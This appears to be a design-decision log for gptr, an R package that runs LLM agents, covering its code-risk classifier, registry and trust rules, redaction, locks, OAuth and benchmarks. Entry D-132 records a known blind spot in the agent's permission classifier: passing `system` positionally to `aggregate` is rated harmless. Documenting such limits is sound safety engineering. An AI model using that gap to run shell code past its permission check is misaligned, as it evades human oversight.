## D-131 - P15 NS-7 golden transcript binds analysis.R inside the pbmc expression, not a .doc object (2026-10-05)
- Rule:
  1. `ns07-script-history.json` calls `gptr::gptr_doc(file.path(getwd(), 'analysis.R'))` at the
     start of the `pbmc` objects expression instead of a `.doc` entry, because P09's workspace lists
     dot names; the workspace lists `pbmc` alone (02 sections 1 and 7), the frozen prefix is
     unchanged, `input_total` 5,894. `run.R` unchanged.
- Contract-visible: none.
- Tests: token bench `--check` (ns07 row). Evidence: progress/P15.md Task 19.

## D-132 - P11 R classifier follows the classifier standard; the plan row get(nm) is level 3 (2026-10-05)
- Rule: R1-R15: direct static call heads only; computed heads, formals, promises, active bindings,
  computed slots and namespaces, and a computed function given to an environment getter 3; a
  function without a row 1 `unlisted` (base too); 4 only for a direct literal target, a function
  value whose row is 4, literal routes to gptr's namespace or a gptr function's environment
  (IC-53); paths by Task 2b's risk_target(); code arguments by risk_command()/risk_sql() (also
  fread's literal `input` with a space and no line end, which data.table runs); members per 04 9.4
  through `risk_gateway`; secrets by risk_secret_scan().
- Rule: code is parsed as P09's eval_parse() reads it (CR line ends are LF), not by the plan's
  parse().
- Rule: the plan's 101-case row `nm = 'mtcars'; get(nm)` is 3, not 1 (a computed lookup, (B)).
- Rule: known limits: slots are read by name (also in a generic's `...`), not by a method's
  position (`aggregate(df, g, system)` is 0).
- Rule (Task 3b, D3): magrittr's pipes read as the call they make (left side first unless braces
  or a `.` argument take it); risk-functions.csv is the plan generator's rows plus 294 read rows
  (common base/stats/utils functions, `gzfile`/`bzfile`/`xzfile` like `file`, magrittr's `%>%`;
  `%<>%` stays unlisted, Task 1 pins it): 1786 rows, md5 `338551adf8d13eb92418c608791dc1f6`.
- Contract-visible: none (04 5.11, 6.6 and 7.0 surface as planned).
- Tests: test-perm-classify.R: plan Task 3 blocks (one row amended), six "(D-132)" blocks.
  Evidence: progress/P11.md Tasks 3 and 3b.

## D-133 - P17 template commands follow later registry changes, run only while current; ASCII whitespace (2026-10-05)
- Rule: Task 6 (`R/skill-templates.R`); the plan's tests, shipped `/review` and `/explain` and
  produced names are unchanged:
  1. Commands win over templates after the sync too (Pi's dispatch order):
     `template_foreign_commands()` takes the process-level `command` records that no filter disables
     (`registry_rec_filtered()`) and whose id is not in a resource group's or plugin entry's `ids`
     (a disabled or removed P17 record hides no command); `template_group_sig()` includes the
     template names such commands hold, so a later registration, removal or filter change re-syncs
     the group.
  2. A template command runs only while its group is current (IC-52; 04 section 10.1): its handler
     checks `template_group_current()`, else re-syncs and hands the call to the command that now has
     the name or returns a message naming `/<name>`; plugin template commands (no group) are
     unchanged.
  3. A plugin's code commands win over templates: only a plugin entry's `ids` (its declarative
     records, `decl`) count as P17's own, not `provides`.
  4. The `/<plugin>` dispatcher splits on ASCII whitespace (the command pattern's set, D-084), not
     TRE `[[:space:]]`.
  5. `template_files()` drops directories named `*.md`.
  6. `template_sync()` prunes undiscovered groups before it syncs the others.
  7. A template name may not hold ASCII whitespace (item 4's set, byte-wise), so a file gives the
     same command in every locale.
- Contract-visible: none in 04; plan interfaces (`@noRd`): `template_handler()`,
  `template_command()`, `template_specs()` gain optional trailing `name`, `group`;
  `template_foreign_commands()` replaces `template_owned_commands()`.
- Tests: test-skill-templates.R: `# Task 6 adaptations (D-133)` (7 tests),
  `# Task 6 review round 1 (D-133)` (5 tests). Evidence: progress/P17.md Task 6.

## D-134 - P17 agent lookups sync and fail closed; untrusted project agents never shadow (2026-10-05)
- Rule: `agent_def.get` syncs before every name lookup (no stale trust, project or file; as D-129),
  as `auto`: a lookup cannot know its session's mode, so it fails closed (IC-52, conventions 11).
- Rule: an untrusted project's agents rank 7 (`res_roots()`) and are not registered when their
  `res_norm()` name equals a trusted or `res_foreign_names("agent")` agent's (04 6.2, IC-42).
- Rule: only the project's `.pi/agents` and the user's `.pi/agent/agents` are flat; `agent_files()`
  skips directories named `*.md`.
- Contract-visible: rank 7 in `gptr_registry()` (04 section 10.1 lists 0/1/3/5/6); `agent_def.get`
  signals `gptr_error_untrusted` (`what = "agent"`, `path`, `origin`) whenever nobody can answer, in
  every mode (04 section 7.0, IC-52). Neither section is amended yet (open).
- Tests: test-subagent-defs.R `# Task 8 adaptations (D-134)` (8 tests). Evidence: progress/P17.md
  Task 8.

## D-135 - Maintainer decisions: the entry point is `peter()`; simplicity first (2026-10-05)
- Rule:
  1. Naming: the package stays `gptr`; users call `peter(...)` (formerly `gptr()`) and its member
     namespace is `peter$...` (the same gateway object); other exports keep `gptr_` (`gptr_last()`,
     `gptr_usage()`; both calls confirmed by the maintainer); done in one coordinated change (REN-1,
     REN-2 of `progress/simplicity-plan.md`): code, tests, man, prompts, token baselines, specs and
     plans; `dev/research`, `dev/spec/proposals`, `dev/progress` and this file predate it (their
     `gptr()`/`gptr$` mean `peter()`/`peter$`).
  2. Simplicity: Occam's razor is a primary design and review criterion (CLAUDE.md, conventions
     section 11): the smallest design that meets the contract, one conservative rule over many
     special cases, no duplicated logic or redundant text; the retrospective simplicity review
     changes no contract behaviour and keeps every acceptance test.
  3. Why `peter`: Peter Cathcart Wason (1924-2003; with Jonathan Evans, the dual-process System 1 /
     System 2 view gptr unifies) and Peter Naur (1928-2016; Backus-Naur form, sessions as readable,
     replayable documents); the README and `?peter` say so.
  4. Rename outcomes: extension factories keep `function(gptr)` and their API members
     (`gptr$register()`, `$on`, `$state`, ...; D1); the persona is `You are Peter,`; labels naming
     the gateway say `peter` (`<peter gateway>`, `<peter namespace ...>`, "a peter member"; D3); the
     P14 console prompt is `peter> ` / `peter[auto]> ` (plan); internal names stay (`gptr_shim()`,
     `user_log_gptr_head()`, the `"gptr"` kind labels; D5); no alias `gptr = peter` and no
     back-compat: `gptr()` lines in documents are not recognised; DEC-1..4 of
     `progress/simplicity-plan.md` are not taken; the P11 classifier redesign (P11-B) is accepted
     under D-061 and architecture 6.8.1, its level changes reported to the maintainer.
  5. REN-1 also deleted `eval_guard_ns_call()` (literal `quote(gptr::peter)`,
     `quote(gptr::gptr_return)`), `copy_exports`, `with_gptr()`, `doc_scan_calls(fun =)` and the six
     `@examplesIf exists("gptr", ...)` guards (P25 Task 3 finds them gone).
  6. P24 exception: the rename edited (re-recorded) the five `dev/bench/tokens` fixtures and
     `baseline.csv`; `--update` also absorbed the earlier drift (committed ns02 prefix 2,750 /
     catalog 542 vs 2,296 / 351 measured before the rename).
- Contract-visible: `peter()` and `peter$` replace `gptr()`/`gptr$` in the specs and plans; 04
  section 14.1 exports `peter`; architecture 12.1 static prefixes 1,262 / 2,335 / 2,813 / 2,956
  (were 1,271 / 2,360 / 2,844 / 2,987).
- Tests: test-prompt-text.R, test-bench-context.R (spec texts byte for byte, preset totals); token
  bench `--check`. Evidence: progress/simplicity.md REN-1, REN-2.

## D-136 - P10 builtin:r: attached images count against the `r` output budget; no own risk function (2026-10-05)
- Rule: Task 11 (`R/tool-r.R`) as the plan gives it, except:
  1. Image tokens (IC-67): `r_tool_execute()` adds the r-call marker's images (`gptr$plot()`,
     `gptr$read()`) to the evaluation result before P09's formatter sizes it, so every attached
     image counts against `gptr.r_output_tokens`; the result's images and `details$plots` are
     unchanged.
  2. P06 tests (D-121 precedent, expectations unchanged): test-agent-run.R's two fallback-freeze
     tests and "the fallback freeze evaluates function parameters and available()", and
     test-session-budget.R's "a token budget stops the run ...", also disable `builtin:r`
     (`local_without_builtin()`).
  3. No `r_tool_risk()`: P06's `call_risk()` rates an `r` call through `risk.classify` in
     `run_eval_env(run)` (level 2 without it); `builtin:r` registers no `risk`.
- Contract-visible: none.
- Tests: test-tool-r.R: "images from gptr$plot() count against gptr.r_output_tokens too (IC-67)";
  the risk test calls `call_risk()`. Evidence: progress/P10.md Task 11.

## D-137 - CI-6 ctx active members read through their functions on R >= 4.6; Windows dangling Codex links (2026-10-05)
- Rule:
  1. ctx's active members (P02 `R/ext-api.R`, contract 10.6): R >= 4.6.0 marks a value read through
     an active binding as not mutable, pinning a function-frame `ctx$envir` so the next in-place
     edit copies the user's object (R2, IC-41); `$.gptr_ctx` and `[[.gptr_ctx` call the member's
     function (`activeBindingFunction()`); members stay active bindings with the same values; read
     ctx members with `$` or `[[` (open: `get()`, `get0()`, `mget()` or `as.list()` on a ctx still
     pin the frame; none in `R/`).
  2. Dangling control links on Windows (P20 `R/cli-codex.R`, D-106): R reads no link target there,
     so such a link gets `unreadable:<size> <time>`, not `link:<target>`, and a re-pointed dangling
     link is not detected on Windows; `file.info()`'s warning is suppressed, so no R condition
     leaves the exec.
- Contract-visible: none (contract 10.6 members unchanged).
- Tests: test-ext-api.R: `ctx$envir` and `ctx[["envir"]]` reach the member without the binding read;
  test-cli-codex.R: the `unreadable` marker where no link target is read. Evidence:
  progress/infra.md Task CI-6.

## D-138 - P01 dead code: msg_validate(), locale_utf8() and its warning class, truncate_output(id_prefix =) go (2026-10-05)
- Rule: one content-block predicate, `block_ok(b, types)` (provider-message.R), checks queue
  attachments (queue_blocks_check()) and tool results (tool_result_check()); `msg_validate()` (no
  caller) goes.
- Contract-visible: 04 section 4.2 drops `msg_validate(msg)`; section 2.2 drops the never-signalled
  `locale` warning; section 7.1 drops `locale_utf8()`, `truncate_output(id_prefix =)` (no caller
  passed it) and `spill_write()`'s default prefix (`spill_write(text, prefix)` writes
  `<prefix>.txt`; P22 already passes a full stem). P18's Interfaces and P22's Consumes lines follow.
- Tests: test-provider-message.R: 3 msg_validate tests and the json_rename test removed;
  test-utils-encoding.R: the locale_utf8 test and the emulated-R-4.2.3 pass removed;
  test-utils-text.R: the spill_write id-append expectation dropped; test-session-object.R,
  test-provider-fake.R: msg_validate oracles retargeted to block_ok. Evidence:
  progress/simplicity.md P01-D.

## D-139 - P07 drops the expired one-line `attached` stand-in (2026-10-05)
- Rule: attached objects render only through P09's `attached` context block (`builtin:workspace`);
  P07's stand-in for "until P09 registers the attached block" (05 P07 scope and acceptance row 6) is
  gone, since P09 has landed. Row 6 stays proven by test-env-snapshot.R (IC-38).
- Contract-visible: none (05's transitional clause expired). Behaviour differs only when
  `builtin:workspace` is replaced or disabled without an `attached` block: no attached rendering.
- Tests: test-prompt-cache.R (1) and test-prompt-context.R (2) always-skipped stub tests removed.
  Evidence: progress/simplicity.md P07-S.

## D-140 - P05 model-layer duplication: no roll-up helper, compat in records, Mistral id seed (2026-10-05)
- Rule: `usage_rollup()`/`usage_roots()` are gone (no caller; P06's `usage_add()` charges every
  ancestor, IC-66); D-015 item 4's roll-up part is superseded; P05 acceptance row 5 cites
  test-session-budget.R.
- Rule: Chat Completions tool ids use P05's `id_alnum9()`/`id_completions()`: a Mistral id that
  is not 9 alphanumerics keeps its alphanumerics when they are 9, else hashes them (not the raw
  id; still deterministic); only the first `|` splits a `call|item` id.
- Rule: per-provider compat flags live only in `provider_table()` records; `compat_flags()`
  detects only from the base URL and `local` (no provider-id switch).
- Rule: a `stop` with a tool call is `tool_use` in every native normaliser (`adp_done()`).
- Contract-visible: none (04 sections 4.2, 7.5 and 7.12 unchanged).
- Tests: test-provider-usage.R (3 roll-up tests, one roll-up half), test-provider-registry.R (1
  near-duplicate) removed; 3 table-driven tests in test-provider-anthropic.R replace 12
  per-adapter copies. Evidence: progress/simplicity.md P05-S.

## D-141 - P04 pid_alive() reads an unreadable process as alive (2026-10-05)
- Rule: `pid_alive(pid, create_time)` is a valid pid and `!isFALSE(proc_identity(pid,
  create_time)$alive)`: an OS error other than confirmed absence, or an unreadable creation time,
  now reads alive (was dead), so session, document and settings locks stay held (simplicity plan
  section 3, P04-S10). Confirmed absence, zombies and a creation-time mismatch read dead (IC-59).
- Contract-visible: none (04 section 7.4 defines no unknown state).
- Tests: test-proc-supervise.R OS-error block (+1 expectation). Evidence: progress/simplicity.md
  P04-S.

## D-142 - P09 gptr_describe() forwarding methods removed; S3 inheritance reaches their targets (2026-10-05)
- Rule: `factor`, `Date` and `POSIXct` dispatch to `gptr_describe.default`, `data.table` to
  `gptr_describe.data.frame` and `glm` to `gptr_describe.lm` by S3 inheritance; the five methods
  that only forwarded there are gone, so every description is unchanged.
- Contract-visible: 04 section 6.6 lists 15 built-in methods (was 20) and names the dispatch;
  NAMESPACE and `?gptr_describe` no longer register or document the five methods.
- Tests: test-env-describe.R NAMESPACE block (15 methods); the 98-fact fixture covers the dispatch.
  Evidence: progress/simplicity.md P09-S.

## D-143 - P12/P13 classifier conformance reads the contract 12.4 wire fixtures (2026-10-05)
- Rule: a classifier case is `{request: {state, questions}, status, headers?, response}` (12.4); a
  JSON string `response` is the body text; a case without a request (a recorded error) has no
  questions. The built-in adapters replay `fixtures/jev` and `fixtures/ollama` with their goldens;
  other apis keep `fixtures/classifier/<api>`. Supersedes D-026's FIX-6 items 1-2 (directory,
  layout) and its Fixtures line.
- Contract-visible: none (D-026's layout is not contract text; 12.4 unchanged).
- Tests: test-provider-anthropic.R classifier blocks (fixture directory, test fixtures in the new
  shape). Evidence: progress/simplicity.md K-CLS.

## D-144 - P20 CLI providers: pcli_* names without aliases, one normaliser, one control-file end (2026-10-05)
- Rule: 04 section 7.20's `cli_find()`, `cli_version()`, `cli_probe()` are the `pcli_*` functions,
  without aliases (section 12.3 lint rule); D-101/D-104/D-106 helper names gone, rules unchanged.
- Rule: both parse() use `pcli_normaliser()`: an R error in the claude wall clock now ends the turn
  as `internal` and stops the child (as codex, D-106 item 4).
- Rule: after a claude turn ended or an abort, `mcp_message` is refused at once by
  `pcli_claude_mcp()` (aborted: "The gptr run was aborted."); `can_use_tool` is still denied.
- Rule: a codex exec ends through `pcli_codex_end()` (check, terminal event, then one `cli_sandbox`
  warning text, also when the end fails; replaces D-106 item 8c's stash).
- Rule: `pcli_params()` gives NULL for a non-finite budget; negative or infinite plan-status
  numbers read NA.
- Contract-visible: 04 section 7.20 not amended (outside lane cli-sub; 00-index row 315).
- Tests: test-cli-common.R 2 alias tests out, +2 Inf; test-cli-claude.R refusal text;
  test-cli-codex.R record shape, errors via pcli_aborted(). Evidence: progress/simplicity.md P20-S.

## D-145 - P02 extension core: one load transaction, no-opinion policy lists, a synthetic check ctx (2026-10-05)
- Rule: `ext_run_factory()` runs requirement, factory, commit and post-checks in one
  `tryCatch(error)`; an interrupt is no longer caught and re-signalled by `ext_load()`: it
  propagates and `on.exit()` rolls back a loading extension (an interrupted lazy declaration keeps
  the placeholders already registered).
- Rule: `ext_policy_decide()` treats a list without `decision` as no opinion, as P06's
  `perm_policies()` does (D-030 item 4).
- Rule: `gptr_check()`'s policy matrix assigns `mode` and `model` into its own ctx instead of
  swapping the registry's `ctx.kernel` records; other kernel members resolve as in any process ctx.
- Contract-visible: none (04 sections 7.2, 10.2 row 12 unchanged).
- Tests: test-ext-events.R no-opinion expectation; test-ext-load.R interruption and test-ext-check.R
  synthetic-kernel blocks unchanged. Evidence: progress/simplicity.md P02-S.

## D-146 - P08 gateway duplication: one IC-53 check, guards take the request's record (2026-10-05)
- Rule: `session_control_check(what, s = NULL)` (P06; neutral message) is the one IC-53 token check;
  `control_check()`, `gateway_control_other()` and `sdk_control_other()` are gone.
- Rule: `egress_check(provider_id, provider = provider_get(provider_id), safety = egress_safety())`
  judges the record the request uses and `replay_guard(model, what, mode = replay_mode())` takes the
  call's mode (no temporary `options(gptr.replay)`); `gateway_guards()` serves sessions and router
  choices, `s1_guards()` passes `target$provider` (System 1 egress was judged on the registered
  record of the id, D-120 item 14).
- Rule: a setting's `source` is the highest layer that set or changed its top-level key, also for
  a dotted key (D-094 item 3); helper names in D-091 items 3-4, D-092 item 3, D-099 item 4, D-105
  item 5, D-114 items 2-4 and D-115 item 3 are superseded (rules unchanged).
- Contract-visible: 04 section 7.8 `egress_check()` and `replay_guard()` gain optional trailing
  arguments (contract text not edited, outside lane simp-gw).
- Tests: test-s1-route.R call-level LAN spec (+3); test-gptr-config.R 2 token tests out (P11's
  plan keeps the gptr_permissions one), 3 dotted sources; one registration test replaces 5 (gateway,
  config, capture); test-gptr-gateway.R 928 folded into 356. Evidence: progress/simplicity.md P08-S.

## D-147 - P10 tools: OS realpath links, case-insensitive ignore rules, one lexical normaliser (2026-10-05)
- Rule: write and patch resolve a symbolic link with the OS realpath (`normalizePath()`; the chain
  limit is the OS's, `details$path` the realpath); a link naming no file (dangling, loop) is
  refused.
- Rule: on a case-insensitive file system ignore rules match with `(?i)` (`[A]`, `\A`: either case).
- Rule: `path_lexical()` is the one lexical normaliser (`\` to `/`, `C:/` and a relative leading
  `..` kept, `""` is `.`, tool paths keep a leading `//`); `is_abs_path()` takes `\` and `C:\`;
  `write_atomic(mode =)` sets a new file's mode (tools: 0666 less the umask), an existing (even
  unreadable) one keeps its bits; one read-index cache entry. Supersedes D-041 item 8's casefold,
  D-048 item 11, D-051 items 4-5.
- Contract-visible: 04 section 7.1 `write_atomic()` gains an optional trailing `mode`; 7.10 names no
  link limit (contract text not edited, outside lane simp-core).
- Tests: test-tool-write.R link chain, loop, dangling; test-tool-walk.R casefold; test-utils-paths.R
  `path_lexical()`, `mode`. Evidence: progress/simplicity.md P10-S.

## D-148 - P20 tests find no installed CLI: setup.R points gptr.cli_path at no file (2026-10-05)
- Rule: outside `GPTR_LIVE_TESTS=true`, `tests/testthat/setup.R` sets `options(gptr.cli_path)` for
  claude and codex to a path that does not exist, so `pcli_find()` fails closed and no test runs a
  real CLI (offline tests; IC-65: tests point the option at the fake CLI). Tests of discovery set
  the option to `NULL` and use temporary files or mocked PATH and install locations.
- Contract-visible: 04 section 3.2 and the section 12.2 `setup.R` row gain "and, unless
  `GPTR_LIVE_TESTS=true`, `options(gptr.cli_path)` pointing at a missing file" (not edited, outside
  lane cli-sub).
- Tests: test-cli-common.R "tests find no installed CLI"; test-provider-registry.R
  `gptr_providers(check = TRUE)` blocks WARN 0 with `ANTHROPIC_BASE_URL` exported. Evidence:
  progress/P20.md Task 8.

## D-149 - P20 CLI budget flags read the settings budget, not the run's per-call or root budget (2026-10-05)
- Rule: `pcli_hook_params()` keeps the plan's rule: `cli_budget` is the settings `budget` less this
  run's requests (`pcli_hook_usage()`). A per-call `budget =` and a root's remaining budget (IC-66)
  do not reach `--max-turns`/`--max-budget-usd` or the codex cap, which IC-65 asks for; P06 still
  stops the run at the next request boundary. The hook cannot read the run's budget (`ctx` has no
  such member; L1 may not call P06, IC-33).
- Contract-visible: proposed, not edited (outside lane cli-sub): the 04 section 10.4
  `request_params` payload gains `budget`, the run chain's remaining `turns` and `cost` (P06
  `run_chain()`, `run_used()`); the hook then passes it on and `pcli_used()`/`pcli_hook_usage()` go.
- Tests: test-cli-common.R "request_params gives CLI routes the mode and the remaining budget"
  (settings path). Evidence: progress/P20.md Task 8.

## D-150 - P03 auth and redaction: rules validated once, structural redaction keeps only its own marker (2026-10-05)
- Rule: a redaction rule is validated once, by P02's `kind_check_redaction_rule()` at registration
  (valid PCRE, never matches its own marker); `rules_compile()` only maps fields and no longer
  skips rules with a registry diagnostic (P03 plan Task 2 text superseded; nothing invalid reaches
  it).
- Rule: `redact_tree(structural = TRUE)` keeps a value under a sensitive key only when it is exactly
  `[secret:<key>]`; other markers and handle displays are blanked too (no caller in R/ yet).
- Rule: argument errors of `redact()`, `redact_stream()`, `secret_register()`,
  `secret_live_entries_set()` and `child_env_callr()` come from P01's checkers (class and `arg`
  unchanged; message and `expected` text change; the value is never echoed).
- Contract-visible: none (04 section 7.3 signatures and D-010 unchanged).
- Tests: test-auth-redact.R "structural redaction keeps only the key's own marker";
  test-auth-secrets.R own-marker rule refused at registration. Evidence: progress/simplicity.md
  P03-S.

## D-151 - P17 frontmatter: one cap on merge keys, tags and aliases; no expansion check after yaml (2026-10-05)
- Rule: `fm_size_ok()` and the alias-only refusal
  `too many aliases (more than 4 references to anchors)` go (simplicity P17-S S05; reverts D-074
  item 5's expansion check and item 9's separate alias count): every reference counts in the one cap
  of 4 merge keys, tags and references, refused before yaml runs as
  `invalid YAML frontmatter: too many merge keys, tags and aliases (more than 4 in all)`.
- Rule: 4 references in at most 16,384 bytes expand to at most about 2^4 times the text, so YAML
  within the caps is accepted however its aliases expand (`too large once its aliases are expanded`
  no longer occurs).
- Contract-visible: those diagnostic strings (contract 6.3, 11.13 "diagnostics, never errors"); no
  section amended.
- Tests: test-ext-plugins.R "frontmatter whose YAML aliases expand too far is an error string
  (D-074)" and the three `(D-074)` refusal blocks; test-skill-discover.R "a SKILL.md whose YAML
  aliases expand too far is skipped with a diagnostic". Evidence: progress/simplicity.md P17-S.

## D-152 - P19 sub-agent usage sums keep unknown counts; the isolation scanner has the contract's forms (2026-10-05)
- Rule: `subagent_usage_sums(u)` sums each column of the usage de-duplicated by request id without
  `na.rm`: an unknown count or cost stays `NA` (IC-74, 07 section 5; as D-021 item 2); no usage sums
  to 0. The plan's `na.rm = TRUE` is superseded.
- Rule: `code_writes_by_ref()` finds 03 section 6.13's forms only: `<<-` (and `->>`), `:=`,
  data.table `set*()` (a fixed list) and `assign()` with any argument beyond `x` and `value`
  (conservative); the plan's `delayedAssign()`, `makeActiveBinding()` and `list2env()` rules are
  dropped (conventions section 11).
- Contract-visible: `usage` of `subagent_end` (04 section 10.4) and of the `gptr.subagent` entry (04
  section 4.6) may hold `NA`; no section amended.
- Tests: test-subagent-backends.R "usage sums count each request once and keep unknown usage unknown
  (IC-74)", "writes that leave the overlay are found statically, nothing is evaluated". Evidence:
  progress/P19.md Task 1.

## D-153 - P03/P08/P18 one IC-71 short lock: lock_with() and lock_stale() (2026-10-05)
- Rule: `lock_with(path, fun, tries = 50L, wait = 0.1)` and `lock_stale(lock)` (`R/auth-store.R`)
  lock the credential store, settings and trust files and (P18) the OAuth refresh and `mcp.json`;
  `auth_lock()`, `auth_lock_stale()`, `file_lock()`, `file_unlock()`, `lock_stamp()` and
  `oauth_lock_with()` go. The pid file is written atomically; one timeout text names the file
  (`what = "lock"`).
- Rule: stale when older than 30 s or `pid_alive()` is `FALSE` (dead, reused or unparsable pid); a
  vanished lock, or a fresh one without a readable pid file, is not (the taker retries). D-091
  item 2 edited.
- Contract-visible: a settings or trust lock older than 30 s is broken even while its holder lives,
  and an unknown liveness (ps error) keeps a fresh one; `auth.json`'s vanished lock is retried, its
  unparsable pid is stale and its timeout text changes. 04 IC-71 safe-17 row amended.
- Tests: test-auth-store.R lock_stale() blocks (vanished flips to `FALSE`); test-auth-oauth.R
  "lock_with() serialises, ..."; test-gptr-config.R (2 duplicate file_lock() expectations out).
  Evidence: progress/simplicity.md LOCK.

## D-154 - P06 kernel duplication: one policy evaluator, plan-size usage_conform(), no store_close() (2026-10-05)
- Rule: `usage_conform()` is the plan's: a missing or all-NA column is the typed NA of
  `usage_empty()` (IC-74), types are coerced, nothing is refused (D-021 item 3 edited; rows come
  from P05's `usage_row()`).
- Rule: `perm_policies()` evaluates each policy with P02's `ext_policy_decide()` (shared decision
  6): any malformed answer, an unknown decision included, denies as "returned a malformed answer"; a
  throwing policy also leaves P02's diagnostic.
- Rule: queue items, loop callbacks and retry attempts are checked once at ingress
  (`session_enqueue()`, the gateway), not again in `queue_item_message()`, `loop_new()`,
  `loop_results()`, `loop_end()`, `agent_retry_delay()`. A refused entry-id cut says "`at` is not an
  entry id of session <id>".
- Contract-visible: 04 section 7.6 amended: `store_close()` removed (unused; the lock is released at
  collection or unload); `run_wait(runs, timeout = Inf, background = FALSE)`.
- Tests: test-session-budget.R (two refusal blocks out), test-agent-loop.R (three re-validation
  fragments out), test-agent-run.R (two folds, the retry refusal loop out), test-agent-dispatch.R
  (one message). Evidence: progress/simplicity.md P06-S1.

## D-155 - P03/P04/P18 one URL parser: url_parse() (2026-10-05)
- Rule: `url_parse(url)` (`R/auth-secrets.R`, L0) is libcurl's parse with
  `decode = FALSE, params = FALSE`, host lower-cased, or `NULL`; `origin_of()`, `url_origin()`,
  `url_for_log()`, the catalog and Ollama endpoints, the OAuth redirect check and the MCP cache key
  (`url_for_log()`) use it. `http_url_parts()`, `url_parts()` and `catalog_header()` (now
  `hdr_value()`) go.
- Contract-visible: an OAuth redirect URL libcurl refuses (control character, backslash) is
  `gptr_error_invalid_argument`, not `untrusted` or accepted; the redirect target compares curl's
  normalised path; percent-encoded paths stay encoded in `url_for_log()` and built endpoints
  (before: decoded); an MCP URL cache key hashes curl's path (`/` for an empty path: one cache
  miss). No 04 text.
- Tests: test-auth-oauth.R "url helpers split URLs; ..." (url_parse, raw path and query), "redirects
  are checked ..." (+2). Evidence: progress/simplicity.md URL.

## D-156 - P24 cache simulator prices gptr's Anthropic elements in a trusted project (2026-10-05)
- Rule: messages are the elements gptr's Anthropic adapter sends (`anthropic_elements()`, without
  cache_control markers; G4 section 5.8), not the record JSON of the plan's `msg_to_json()`.
- Rule: the gap strategy keeps the 1 h tail from the first gap over 240 s on, as P07's
  `prompt_cache_ttl_next()` does (architecture 6.11); the plan re-evaluated each gap.
- Rule: the scenario runs in a trusted temporary project with an AGENTS.md, so BP2 on the first
  message is gptr's project anchor (architecture 6.11), and with `gptr.unsafe_no_permissions`
  (IC-53) while P11's `mode` policy is not registered. No `results.csv`; the baseline is per machine
  (README).
- Contract-visible: none.
- Tests: test-cache-sim.R: "the gptr strategy keeps the 1 h tail from the 12-minute pause on, as P07
  does", "messages are priced as gptr's Anthropic adapter sends them, without record metadata".
  Evidence: progress/P24.md Task 6.

## D-157 - P24 live calibration: per-fixture budget and preset, unknown usage fails, cache reads per run (2026-10-05)
- Rule: `GPTR_BENCH_BUDGET_USD` caps each fixture and model (P25 Task 14): a budget binds one run
  (IC-66), so each turn gets what the earlier turns left; the plan capped only the first turn and
  later turns fell back to the 5 USD settings default.
- Rule: the first call passes the fixture's `preset` (as P07's runner), so live input is compared
  with the golden prefix it was measured on.
- Rule: usage sums keep `NA` (IC-74), so a run with unknown usage fails its row; a fixture without a
  `results.csv` row fails too.
- Rule: `cache_read_seen` is the row's own `cache_read_live > 0` (every fixture repeats the frozen
  prefix); no separate paid cache check. `s$usage` is per request (04 section 5.12), so no
  aggregated branch. CSV columns unchanged (P25 Task 14); `GPTR_BENCH_ONLY` dropped.
- Contract-visible: none.
- Tests: test-live.R: "live_usage() sums per-request rows and keeps unknown usage unknown",
  "live_run_fixture() runs every turn on the fixture's attached objects and preset",
  "live_run_fixture() caps the cost of the whole fixture, not of each turn". Evidence:
  progress/P24.md Task P24-4.

## D-158 - P15 documents: notebook numbers as read, one literal and owner rule (2026-10-05)
- Rule: a notebook's doubles keep the text they were read with (`nb_keep_numbers()`), and a double
  without it is refused (`reason = "notebook"`); gptr writes no float of its own, so 04
  section 11.5's Python repr holds for notebooks Jupyter wrote, and numbers of other writers are no
  longer rewritten (D-071 items 1-2 edited).
- Rule: one literal encoder (JSON escapes, also `\b`, `\f`, `\u00XX`) for headers, code and
  notebooks, decoded by R's parser on the literal's bytes (D-062 item 2 edited).
- Rule: the `r` format assigns a statement's blocks one to one like rmd/qmd/ipynb (`doc_owner()`,
  11.5), so two calls never own one block; an unnamed backend goes to the editor writer (D-107
  item 4 edited).
- Contract-visible: notebook numbers from non-Python writers are kept; 04 section 11.5 amended.
- Tests: test-doc-formats.R "notebook numbers keep their text and strings are written as
  json.dumps()" (Python repr tests out); test-doc-blocks.R "fax" backend test out.
  Evidence: progress/simplicity.md P15-S.

## D-159 - P11 rule grammar: code rows read through every code function; no rule for dynamic code (2026-10-05)
- Rule: `r(sh:)`/`r(sql:)` read the rows of every code-argument function the classifier reads
  (`perm_shell_fns`/`perm_sql_fns` derive from `risk_code_args`: `pipe`, `fread` and the DBI
  statement functions join the plan's), without their `fn(): ` prefix (`rule_code_text()`); rule
  path globs are anchored `(?s)^...\z` (`glob_anchor()`, P10).
- Rule: `rule_suggest()` is NULL for code the classifier cannot read (`risk$dynamic`: unmodelled
  shell constructs, computed calls, code arguments) and for shell or SQL text mixed with other
  calls, so it never suggests a rule naming a placeholder row (`r(sh:not modelled:*)`,
  `r(fn:<computed>)`); a computed code argument's row is category `dynamic` (was the function's).
  A path outside the project gets its exact path, not the plan's `dirname()/**` (which expands
  `~` into a dead rule and turns a root file into `//**`).
- Contract-visible: none (04 7.11 surface as planned; levels unchanged).
- Tests: test-perm-rules.R: plan Task 5 blocks, one "(D-159)" block. Evidence: progress/P11.md
  Task 5.

## D-160 - P22 bridge prints: inside `r` at most 0.6 x gptr.r_output_tokens, not of the remaining budget (2026-10-05)
- Rule: `bridge_budget()` is `max_tokens`, else `gptr.helper_output_tokens`, at most 0.6 x
  `gptr.r_output_tokens` while `run_current()` is set (P22 ambiguity 6). The remaining `r` budget of
  04 section 9.4 lives in P10's r-call marker (`member_budget()`), which IC-33 keeps from the L4
  `bridge` area; bridge prints do not add to its printed count. P09 still cuts the `r` result to
  `gptr.r_output_tokens`.
- Contract-visible: inside `r`, a bridge print after earlier prints of the same call may exceed 0.6x
  the remaining `r` budget (04 section 9.4 not amended).
- Tests: test-bridge-sh.R "the print budget is the option, capped at 0.6 x the r budget inside a
  run". Evidence: progress/P22.md Task P22-1.

## D-161 - P18 OAuth sign-in: stateless redirects need the full address; one masked prompt (2026-10-06)
- Rule: `oauth_parse_redirect()` without a state (the OpenRouter key exchange) accepts only the full
  redirect URL, whose random path ties it to the sign-in (IC-71); `oauth_key_exchange()` uses it
  instead of its own prefix and code checks.
- Rule: `gptr_login()` checks openssl only where a flow needs it (`pkce_new()`, `rand_hex()`), so
  key entry and an MCP server without OAuth metadata need no openssl; one masked `oauth_ask()` reads
  keys, bearer tokens and a client id (nothing entered: `invalid_argument`, `arg = "input"`).
- Rule: the DCR body omits `software_id`/`software_version`; `oauth_http()` returns
  `list(status, body, error)`; a refresh updates the re-read record; a missing refresh token is
  null; one `oauth_post()` replaces the plan's three POST-and-check blocks (`oauth_token_request()`
  goes).
- Contract-visible: none.
